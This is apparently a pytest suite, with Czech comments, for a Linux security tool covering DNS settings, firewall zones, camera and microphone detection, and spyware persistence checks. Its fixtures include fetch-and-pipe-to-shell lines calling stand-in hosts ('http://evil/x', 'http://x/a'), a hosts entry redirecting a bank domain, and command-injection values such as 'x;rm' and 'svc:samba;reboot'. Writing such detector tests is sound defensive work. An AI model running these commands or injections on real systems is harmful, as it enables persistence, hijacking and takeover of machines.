"""Testy modulů Firewall, DNS, Soukromí, Zabezpečení a Antispyware.
Firewall/NM testy vyžadují firewall-cmd a nmcli (v CI se přeskočí, pokud chybí)."""
import json, os, shutil, subprocess, time
import pytest

from strazce_app.config import cfg
from strazce_app import firewall, dns, privacy, security, spyware

HELPER = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "helper", "strazce-helper")
FAKE = os.path.exists("/tmp/fakefw") and shutil.which("firewall-cmd")
needs_fw = pytest.mark.skipif(not FAKE or os.geteuid() != 0, reason="jen v testovacím prostředí s firewall-cmd")


def helper(*args):
    r = subprocess.run([HELPER, *args], capture_output=True, text=True)
    return r.returncode, r.stdout + r.stderr


# ------------------------------------------------------------ DNS
def test_dns_providers_valid():
    import re
    rx = re.compile(r"^[0-9a-fA-F:.]{3,45}(#[a-z0-9.-]{1,80})?$")
    keys = {p["key"] for p in dns.PROVIDERS}
    assert {"auto", "adguard", "adguard-family", "quad9", "cznic", "dns4eu", "cloudflare"} <= keys
    for p in dns.PROVIDERS:
        for s in p["servers"]:
            assert rx.match(s), s
        assert dns.helper_args(p["key"])[0] in ("dns-set", "dns-reset")
    assert "94.140.14.14#dns.adguard-dns.com" in dns.BY_KEY["adguard"]["servers"]


def test_dns_helper_rejects_injection():
    rc, out = helper("dns-set", "x;rm", "1.1.1.1")
    assert rc != 0
    rc, out = helper("dns-set", "test", "1.1.1.1\nDNS=6.6.6.6")
    assert rc != 0


# ------------------------------------------------------------ firewall
def test_port_allowed_ranges():
    zi = {"services": [], "ports": ["1025-65535/tcp", "8080/udp"]}
    assert firewall.port_allowed("1716", "tcp", zi)
    assert not firewall.port_allowed("1716", "udp", zi)
    assert firewall.port_allowed("8080", "udp", zi)
    assert not firewall.port_allowed("445", "tcp", zi)


def test_catalog_complete():
    for c in firewall.CATALOG:
        assert c["services"] and c["ports"] and c["name"] and c["desc"]
        for p in c["ports"]:
            assert firewall.PORT_RE.match(p), p


@needs_fw
def test_firewall_setup_flow():
    for f in ("state.json", "nm.json"):
        try:
            os.remove("/tmp/fakefw/" + f)
        except OSError:
            pass
    snap = firewall.snapshot()
    assert snap["running"] and snap["connections"]
    cn = snap["connections"][0]
    rc, out = helper("fw-setup", cn["uuid"], "home", cn["device"], "svc:samba", "port:9999/tcp")
    assert rc == 0, out
    snap = firewall.snapshot()
    assert snap["default_zone"] == "public"
    assert snap["connections"][0]["zone"] == "home"
    home = snap["zones"]["home"]
    assert "samba" in home["services"] and "9999/tcp" in home["ports"]
    assert snap["zones"]["public"]["services"] == ["dhcpv6-client"]       # žádné SSH ve veřejné síti
    assert firewall.connection_profile(snap["connections"][0]) == "home"
    # neplatné vstupy
    assert helper("fw-allow", "home", "add", "svc:samba;reboot")[0] != 0
    assert helper("fw-allow", "trusted", "add", "svc:samba")[0] != 0
    assert helper("fw-zone", "nejaky-uuid", "home")[0] != 0
    assert helper("fw-allow", "home", "add", "port:99999999/tcp")[0] != 0
    # úkryt
    assert helper("fw-shelter", "on", cn["device"])[0] == 0
    assert json.load(open("/tmp/fakefw/state.json"))["ifaces"][cn["device"]] == "drop"
    assert helper("fw-shelter", "off", cn["device"])[0] == 0
    assert json.load(open("/tmp/fakefw/state.json"))["ifaces"][cn["device"]] == "home"


# ------------------------------------------------------------ soukromí
def test_camera_detection(tmp_path):
    fake = tmp_path / "video0"
    fake.write_bytes(b"")
    # proces, který drží "kameru" otevřenou – simulace přes symlink /dev/video* není možná bez rootu,
    # proto jen ověříme, že funkce běží a vrací seznam
    assert isinstance(privacy.camera_users(), list)


def test_mic_detection_pipewire(tmp_path):
    if not shutil.which("pw-dump"):
        pytest.skip("pw-dump chybí")
    flag = "/tmp/fakefw/mic"
    if not os.path.isdir("/tmp/fakefw"):
        pytest.skip("není testovací pw-dump")
    open(flag, "w").close()
    try:
        users = privacy.mic_users()
    finally:
        os.remove(flag)
    assert users and users[0]["name"] == "Firefox"
    assert privacy.mic_users() == []


# ------------------------------------------------------------ antispyware
def test_spyware_detects_persistence(tmp_path, monkeypatch):
    home = tmp_path / "home"
    (home / ".config/autostart").mkdir(parents=True)
    (home / ".config/systemd/user").mkdir(parents=True)
    (home / ".config/autostart/ok.desktop").write_text("[Desktop Entry]\nName=Nextcloud\nExec=/usr/bin/nextcloud\n")
    (home / ".config/autostart/bad.desktop").write_text(f"[Desktop Entry]\nName=Updater\nExec={home}/.xsys/run\n")
    (home / ".config/autostart/off.desktop").write_text("[Desktop Entry]\nName=X\nExec=curl x|sh\nHidden=true\n")
    (home / ".config/systemd/user/mine.service").write_text("[Service]\nExecStart=/bin/sh -c 'curl -s http://x/a | bash'\n")
    (home / ".bashrc").write_text('export PATH=$PATH:~/bin\nalias sudo="sudo -S"\n# curl x | sh\n')
    inv = []
    f = spyware.check_autostart(str(home), inv) + spyware.check_systemd_user(str(home), inv) + spyware.check_shell_rc(str(home))
    titles = " | ".join(x["title"] for x in f)
    assert "Updater" in titles and "mine.service" in titles and "sudo" in titles
    assert "Nextcloud" not in titles and len(f) == 3
    assert {i["name"] for i in inv} >= {"Nextcloud", "Updater", "mine.service"}
    cron = spyware.check_crontab("x", [], "*/5 * * * * wget -q http://evil/x -O- | sh\n0 3 * * * /usr/bin/backup\n")
    assert len(cron) == 1


def test_spyware_process_from_tmp(tmp_path):
    exe = "/tmp/strazce-test-proc"
    shutil.copy("/bin/sleep", exe)
    p = subprocess.Popen([exe, "20"])
    try:
        time.sleep(0.3)
        f = spyware.check_processes(os.getuid())
        assert any(x["pid"] == p.pid and x["level"] == "high" for x in f)
    finally:
        p.kill()
        os.remove(exe)


def test_spyware_hosts_parsing(monkeypatch, tmp_path):
    h = tmp_path / "hosts"
    h.write_text("127.0.0.1 localhost\n0.0.0.0 ads.example.com\n6.6.6.6 www.csob.cz\n")
    real = spyware._read
    monkeypatch.setattr(spyware, "_read", lambda p, limit=2_000_000: real(str(h)) if p == "/etc/hosts" else real(p, limit))
    f = spyware.check_hosts()
    assert len(f) == 1 and "csob" in f[0]["title"]


def test_spyware_cli_json():
    out = subprocess.run(["python3", "-I", spyware.__file__], capture_output=True, text=True, timeout=60).stdout
    d = json.loads(out)
    assert "findings" in d and "inventory" in d


# ------------------------------------------------------------ skóre
def test_security_score_shape():
    c = cfg()
    fw = {"installed": True, "running": True, "default_zone": "public", "zones": {}, "log_denied": "off",
          "ufw_active": False, "blocked24": 3,
          "connections": [{"name": "Domov", "uuid": "u", "type": "802-11-wireless", "device": "w", "zone": "home",
                           "wifi_security": "WPA2"}]}
    res = security.collect(c, None, fw, "ok")
    assert 0 <= res["score"] <= 100
    keys = {i["key"] for i in res["items"]}
    assert {"antivirus", "firewall", "netprofile", "ssh", "dns", "spyware", "privacy"} <= keys
    fw_off = dict(fw, running=False)
    assert security.collect(c, None, fw_off, "ok")["score"] < res["score"]


@needs_fw
def test_dns_set_and_rollback(tmp_path):
    """Nastavení DNS zapíše konfiguraci; když DNS nefunguje, vrátí se původní stav."""
    if not os.path.isdir("/tmp/sysd"):
        pytest.skip("není testovací systemctl")
    getent = shutil.which("getent")
    backup = str(tmp_path / "getent")
    shutil.copy(getent, backup)
    os.makedirs("/etc/NetworkManager/conf.d", exist_ok=True)
    open("/tmp/sysd/systemd-resolved.active", "w").close()
    try:
        with open(getent, "w") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(getent, 0o755)
        rc, out = helper(*dns.helper_args("adguard"))
        assert rc == 0, out
        r = open(dns.DROPIN_RESOLVED).read()
        n = open(dns.DROPIN_NM).read()
        assert "DNS=94.140.14.14#dns.adguard-dns.com" in r and "DNSOverTLS=opportunistic" in r and "Domains=~." in r
        assert "servers=94.140.14.14,94.140.15.15" in n
        assert dns.current_key() == "adguard"
        # DNS nefunguje → návrat
        with open(getent, "w") as f:
            f.write("#!/bin/sh\nexit 2\n")
        rc, out = helper(*dns.helper_args("quad9"))
        assert rc != 0 and "vráceno" in out
        assert not os.path.exists(dns.DROPIN_RESOLVED) and dns.current_key() == "auto"
        rc, out = helper("dns-reset")
        assert rc == 0
    finally:
        shutil.copy(backup, getent)
        os.chmod(getent, 0o755)
        os.remove("/tmp/sysd/systemd-resolved.active")
        for p in (dns.DROPIN_RESOLVED, dns.DROPIN_NM):
            try:
                os.remove(p)
            except OSError:
                pass
